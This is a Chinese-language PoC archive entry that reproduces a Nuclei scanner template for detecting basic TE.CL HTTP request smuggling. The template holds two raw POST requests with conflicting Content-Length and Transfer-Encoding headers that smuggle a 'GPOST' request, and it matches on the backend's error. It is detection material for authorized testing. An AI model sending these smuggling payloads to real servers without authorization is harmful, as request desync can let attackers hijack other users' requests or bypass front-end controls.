---
title: 'te-cl-http-smuggling: Basic TE.CL - HTTP Request Smuggling'
cve: ''
severity: 低危
type: ''
vendor: ''
product: te-cl-http-smuggling
published: '2025-11-11'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/smuggling/te-cl-http-smuggling.yaml
biupoc_url: https://poc.biu.life/ti/w28O87xZ-eJwC3L9_JB5_g9dUKdelkvz3RKmybkpm8oLkdvig1wIUs0Ktqs-TZ1XgAuTkh-w-OU23nA--ctFLukW1kwiO9rWAS2TWg
references:
- https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl
- https://portswigger.net/web-security/request-smuggling
- https://sc.scomurr.com/http-request-smuggling-te-cl-vulnerability/
- https://github.com/projectdiscovery/nuclei-templates/issues/4087
- https://www.youtube.com/watch?v=kIRIV-BwBTE
- https://pentest-tools.com/vulnerabilities-exploits/basic-tecl-http-request-smuggling_28118
- https://www.imperva.com/learn/application-security/http-request-smuggling/
- https://www.fastly.com/learning/security/what-is-http-request-smuggling
---

# te-cl-http-smuggling: Basic TE.CL - HTTP Request Smuggling

> 数据来源：[BiuPoC](https://poc.biu.life/ti/w28O87xZ-eJwC3L9_JB5_g9dUKdelkvz3RKmybkpm8oLkdvig1wIUs0Ktqs-TZ1XgAuTkh-w-OU23nA--ctFLukW1kwiO9rWAS2TWg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：te-cl-http-smuggling
- **收录日期**：2025-11-11
- **PoC 状态**：Public

## 描述

Detected a potential TE.CL request smuggling condition where an injected Transfer-Encoding header conflicted with an existing Content-Length header, causing differing parsing behavior between proxy and backend.

## PoC

```yaml
id: te-cl-http-smuggling

info:
  name: Basic TE.CL - HTTP Request Smuggling
  author: pdteam,akincibor
  severity: low
  description: |
    Detected a potential TE.CL request smuggling condition where an injected Transfer-Encoding header conflicted with an existing Content-Length header, causing differing parsing behavior between proxy and backend.
  reference:
    - https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl
  metadata:
    verified: true
    max-request: 2
  tags: te-cl,smuggling,vuln

http:
  - raw:
      - |+
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Content-length: 4
        Transfer-Encoding: chunked

        5c
        GPOST / HTTP/1.1
        Content-Type: application/x-www-form-urlencoded
        Content-Length: 15

        x=1
        0

      - |+
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Content-length: 4
        Transfer-Encoding: chunked

        5c
        GPOST / HTTP/1.1
        Content-Type: application/x-www-form-urlencoded
        Content-Length: 15

        x=1
        0

    unsafe: true

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2, "Unrecognized method GPOST")'
# digest: 4a0a00473045022023f54c3094b0c650edc58c79607f54f02e093c102c3d797264d4e93b58cd17bc022100b07cd8850e7ce15e5a682478f59a8c82971a28f65d24c37b6a78bc3770223a8d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_te-cl-http-smuggling-basic-te-cl-http-request-smuggling.yaml`](../../pocs/2025/2025_te-cl-http-smuggling-basic-te-cl-http-request-smuggling.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/smuggling/te-cl-http-smuggling.yaml
- https://portswigger.net/web-security/request-smuggling/lab-basic-te-cl
- https://portswigger.net/web-security/request-smuggling
- https://sc.scomurr.com/http-request-smuggling-te-cl-vulnerability/
- https://github.com/projectdiscovery/nuclei-templates/issues/4087
- https://www.youtube.com/watch?v=kIRIV-BwBTE
- https://pentest-tools.com/vulnerabilities-exploits/basic-tecl-http-request-smuggling_28118
- https://www.imperva.com/learn/application-security/http-request-smuggling/
- https://www.fastly.com/learning/security/what-is-http-request-smuggling
